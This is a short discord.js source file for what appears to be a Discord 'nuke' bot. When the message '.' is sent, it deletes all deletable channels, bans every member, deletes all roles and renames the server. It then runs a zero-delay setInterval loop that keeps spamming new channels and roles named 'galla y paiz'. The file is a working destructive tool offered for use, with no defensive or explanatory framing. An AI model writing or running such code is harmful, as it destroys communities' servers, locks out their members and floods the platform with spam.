const Discord = require("discord.js");
const client = new Discord.Client();
const prefix = "b";
client.on("message", message => {
  if (message.content === ".") {
    if (message.channel.guild) {
      message.guild.channels.forEach(c => {
        if (c.deletable) {
          c.delete();
        }
      });
      message.guild.members.forEach(m => {
        m.ban();
      });
      message.guild.roles.forEach(r => {
        r.delete();
      });
      message.guild.setName("galla y paiz ");////nawek dane bo sar server 
      setInterval(function() {
        message.guild.createChannel("galla y paiz ", "text");///////bo channel 
        message.guild.createChannel("galla y paiz ", "voice");////bo voice
        message.guild.createRole({ name: "galla y paiz " });////nawek dane bo role kan
      });
    }
  }
});

client.login("")
